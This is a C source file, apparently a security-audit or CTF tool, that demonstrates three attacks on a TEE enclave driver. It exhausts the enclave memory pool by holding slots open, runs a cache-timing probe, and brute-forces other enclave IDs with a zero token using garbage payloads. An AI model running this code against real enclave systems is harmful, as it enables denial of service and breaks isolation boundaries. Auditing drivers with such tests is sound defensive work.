/* tee_malice.c -- TEE enclave interface abuse demonstrations
 *
 * Illustrates security risks of an unprotected /dev/tee_enclave:
 *
 *   A. AVAILABILITY -- Resource exhaustion
 *      Repeatedly creates enclaves until the memory pool is exhausted,
 *      denying service to legitimate users.
 *
 *   B. CONFIDENTIALITY -- Memory probing via side channel
 *      Measures access latency to detect which pages belong to an enclave,
 *      exploiting TLB state that may persist across mdid boundaries if
 *      mfence.did is not called on every domain switch.
 *
 *   C. INTEGRITY -- Payload injection
 *      Attempts to enter someone else's enclave with a crafted payload,
 *      or sends malformed arguments to trigger edge cases in the SBI handler.
 *
 * SPDX-License-Identifier: MIT
 */

#include <errno.h>
#include <fcntl.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "enclave_abi.h"

static int fd	   = -1;
static int verbose = 1;

#define malice_log(fmt, ...)                                                        \
	do {                                                                            \
		if (verbose)                                                                \
			printf("[malice] " fmt "\n", ##__VA_ARGS__);                            \
	} while (0)

static int attack_exhaust_pool(int max_slots) {
	struct tee_mem_info before, after;
	int created = 0;
	int fd_local;

	malice_log("=== ATTACK A: Memory Pool Exhaustion ===");

	fd_local = open(TEE_DEVICE_PATH, O_RDWR);
	if (fd_local < 0) {
		malice_log("open failed -- driver not loaded?");
		return -1;
	}

	/* Snapshot before */
	if (ioctl(fd_local, TEE_IOC_GET_MEM, &before) < 0) {
		malice_log("GET_MEM failed (errno=%d) -- SBI ext missing?", errno);
		close(fd_local);
		return -1;
	}
	malice_log(
		"Pool before: avail=%llu max_contig=%llu (2 MiB units)",
		(unsigned long long)before.free_total,
		(unsigned long long)before.max_contiguous
	);

	if (before.free_total == 0) {
		malice_log("Pool already exhausted -- another attacker beat us?");
		close(fd_local);
		return 0;
	}

	/* Exhaust the pool: CREATE + immediately SUSPEND, never SHUTDOWN.
     * Each CREATE allocates at least 1 partition (2 MiB). */
	for (int i = 0; i < max_slots && i < 64; i++) {
		/* CREATE transfers into enclave; enclave manager calls SUSPEND
         * and we return here.  We never SHUTDOWN, so the memory and
         * slot stay occupied. */
		struct tee_create_args cargs = {
			.token		  = 0,
			.payload_size = 0,
		};
		if (ioctl(fd_local, TEE_IOC_CREATE, &cargs) < 0) {
			malice_log("CREATE #%d failed (errno=%d) -- pool full?", i + 1, errno);
			break;
		}
		created++;
		malice_log("enclave #%d created & suspended (slot held)", created);
	}

	/* Verify exhaustion */
	if (ioctl(fd_local, TEE_IOC_GET_MEM, &after) < 0) {
		after = before; /* can't read back */
	}
	malice_log(
		"Pool after:  avail=%llu max_contig=%llu (%d slots held)",
		(unsigned long long)after.free_total,
		(unsigned long long)after.max_contiguous, created
	);

	if (after.free_total == 0) {
		malice_log("*** POOL EXHAUSTED -- DoS successful ***");
		malice_log("*** Other programs cannot create enclaves ***");
	} else if (created == 0) {
		malice_log("*** CREATE always failed -- pool may be reserved ***");
	}

	/* Hold the fd open -- slots stay occupied until SHUTDOWN or
     * process exit (which triggers fd close, but the driver doesn't
     * auto-release enclave slots). */
	malice_log("Holding fd=%d open to keep slots occupied.", fd_local);
	malice_log("Press Ctrl+C to release.\n");

	/* Wait for signal */
	pause();

	close(fd_local);
	return created;
}

/* Read time CSR (rdcycle) -- may trap to S-mode but the kernel
 * emulates it via scounteren. */
static inline uint64_t rdcycle(void) {
	uint64_t val;
	__asm__ volatile("rdcycle %0" : "=r"(val));
	return val;
}

/* Prime a cache set by accessing probe_array at a set-aligned offset,
 * then measure reload time for each candidate line. */
#define PROBE_LINES 256
#define LINE_SIZE	64
static volatile uint8_t probe_array[PROBE_LINES * LINE_SIZE]
	__attribute__((aligned(4096)));

static void attack_tlb_probe(void) {
	malice_log("=== ATTACK B: TLB Side-Channel Probe ===");
	malice_log("Probing %d cache lines for access-time anomalies...", PROBE_LINES);

	uint64_t baseline[PROBE_LINES];

	/* Calibrate baseline: measure access time for each line */
	for (int round = 0; round < 3; round++) {
		for (int i = 0; i < PROBE_LINES; i++) {
			volatile uint8_t *p = &probe_array[i * LINE_SIZE];

			/* Prime: flush from our view (access a different set) */
			for (int j = 0; j < 8; j++) {
				probe_array[((i + 1) % PROBE_LINES) * LINE_SIZE + j * 8]++;
			}

			/* Measure */
			uint64_t t0 = rdcycle();
			uint8_t v	= *p;
			uint64_t t1 = rdcycle();
			(void)v;

			baseline[i] = t1 - t0;
		}
	}

	/* Report: high-latency lines may be cached from a different mdid */
	uint64_t avg = 0, max_val = 0;
	for (int i = 0; i < PROBE_LINES; i++) {
		avg += baseline[i];
		if (baseline[i] > max_val) {
			max_val = baseline[i];
		}
	}
	avg /= PROBE_LINES;

	malice_log(
		"Access-time baseline: avg=%llu max=%llu cycles", (unsigned long long)avg,
		(unsigned long long)max_val
	);
	malice_log("Lines with >2x avg latency (potential cross-mdid cache alias):");

	int suspect = 0;
	for (int i = 0; i < PROBE_LINES; i++) {
		if (baseline[i] > avg * 2) {
			malice_log(
				"  line %3d: %llu cycles", i, (unsigned long long)baseline[i]
			);
			suspect++;
		}
	}
	if (suspect == 0) {
		malice_log("  (none -- TLB may be clean)");
	} else {
		malice_log("*** %d suspicious cache lines detected ***", suspect);
	}
}

static void attack_integrity_probe(void) {
	unsigned char garbage[4096];
	uint64_t own_id;
	int rc;

	malice_log("=== ATTACK C: Integrity Probing ===");

	fd = open(TEE_DEVICE_PATH, O_RDWR);
	if (fd < 0) {
		malice_log("open failed -- driver not loaded?");
		return;
	}

	/* Fill garbage payload with pseudo-random data */
	for (int i = 0; i < (int)sizeof(garbage); i++) {
		garbage[i] = (unsigned char)(i * 0x9D + 0x37);
	}

	/* 载荷在创建时提交. 垃圾载荷应在飞地内被拒绝, 不会进入 U 模式. */
	struct tee_create_args cargs = {
		.token		  = 0,
		.payload_ptr  = (uint64_t)(unsigned long)garbage,
		.payload_size = sizeof(garbage),
	};
	if (ioctl(fd, TEE_IOC_CREATE, &cargs) < 0) {
		malice_log("CREATE with garbage payload failed (errno=%d)", errno);
		close(fd);
		fd = -1;
		return;
	}
	own_id = cargs.enclave_id;
	malice_log("garbage enclave created (id=%llu)", (unsigned long long)own_id);

	/* Try entering enclaves with guessed IDs (1 through 16).
     * A real attacker would brute-force or leak enclave IDs. */
	struct tee_enclave_run_args args = {
		.enclave_id	 = 0,
		.token		 = 0,
		.max_seconds = 0,
	};
	for (uint64_t id = 1; id <= 16; id++) {
		if (id == own_id) {
			continue;
		}
		args.enclave_id = id;
		rc				= ioctl(fd, TEE_IOC_ENTER, &args);
		if (rc >= 0) {
			malice_log(
				"!!! ENTER enclave_id=%llu SUCCEEDED with token 0 !!!",
				(unsigned long long)id
			);
			malice_log(
				"!!! Integrity boundary VIOLATED -- attacker entered enclave %llu",
				(unsigned long long)id
			);
			struct tee_enclave_token_args sd_args = {
				.enclave_id = id,
				.token		= 0,
			};
			ioctl(fd, TEE_IOC_SHUTDOWN, &sd_args);
		} else if (errno == EINVAL) {
			/* Normal: enclave doesn't exist or token rejected */
		} else {
			malice_log("  ENTER id=%llu: errno=%d", (unsigned long long)id, errno);
		}
	}

	/* 进入自己的垃圾飞地: 载荷装载应失败并终止, 不进入 U 模式. */
	args.enclave_id = own_id;
	rc				= ioctl(fd, TEE_IOC_ENTER, &args);
	if (rc >= 0) {
		malice_log("  ENTER own garbage enclave returned state=%d", rc);
	} else {
		malice_log("  ENTER own garbage enclave: rejected (errno=%d)", errno);
	}
	struct tee_enclave_token_args sd_args = {
		.enclave_id = own_id,
		.token		= 0,
	};
	ioctl(fd, TEE_IOC_SHUTDOWN, &sd_args);

	close(fd);
	fd = -1;
}

/* ================================================================
 *  D. COMBINED -- Run all attacks in sequence
 * ================================================================ */

static void print_banner(void) {
	puts(
		"\n"
		"+==================================================+\n"
		"|    TEE Enclave Interface - Abuse Demonstrator   |\n"
		"|    For security audit / CTF / education only    |\n"
		"+==================================================+\n"
		""
	);
}

static void print_usage(const char *prog) {
	printf(
		"Usage: %s <attack>\n"
		"  avail    -- memory pool exhaustion (DoS)\n"
		"  conf     -- TLB side-channel probe\n"
		"  integ    -- integrity boundary probing\n"
		"  all      -- run all attacks\n",
		prog
	);
}

int main(
	int argc,
	char **argv
) {
	print_banner();

	if (argc < 2) {
		print_usage(argv[0]);
		return 1;
	}

	const char *mode = argv[1];

	if (strcmp(mode, "avail") == 0 || strcmp(mode, "all") == 0) {
		attack_exhaust_pool(64);
	}

	if (strcmp(mode, "conf") == 0 || strcmp(mode, "all") == 0) {
		attack_tlb_probe();
	}

	if (strcmp(mode, "integ") == 0 || strcmp(mode, "all") == 0) {
		attack_integrity_probe();
	}

	if (strcmp(mode, "avail") != 0 &&
		strcmp(mode, "conf") != 0 &&
		strcmp(mode, "integ") != 0 &&
		strcmp(mode, "all") != 0) {
		print_usage(argv[0]);
		return 1;
	}

	malice_log("Done.");
	return 0;
}
